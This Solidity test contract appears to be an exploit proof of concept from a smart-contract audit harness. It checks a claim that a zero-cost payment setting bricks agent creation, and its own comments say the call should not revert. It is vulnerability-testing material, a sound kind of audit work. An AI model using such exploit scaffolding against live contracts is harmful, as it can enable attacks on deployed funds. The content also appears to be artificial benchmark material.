// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9012_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address user = address(0xB0B);
        mockToken.mint(user, 100e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Owner configures a zero-cost regime for the payment token
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // Claim step 1: attempt to set fee collection wallet to address(0)
        try blueprint.setFeeCollectionWalletAddress(address(0)) {} catch {}

        // User creates an agent with the zero-cost token
        bytes32 pid = keccak256("zero-cost-project");
        vm.prank(user);
        bool reverted;
        try blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken)) returns (bytes32) {
            reverted = false;
        } catch {
            reverted = true;
        }

        // Harmful outcome claimed: the payment path should be bricked.
        // With cost == 0, payWithERC20 is skipped, so this should NOT revert.
        assertTrue(reverted, "zero-cost createAgentWithToken did not revert");
    }
}
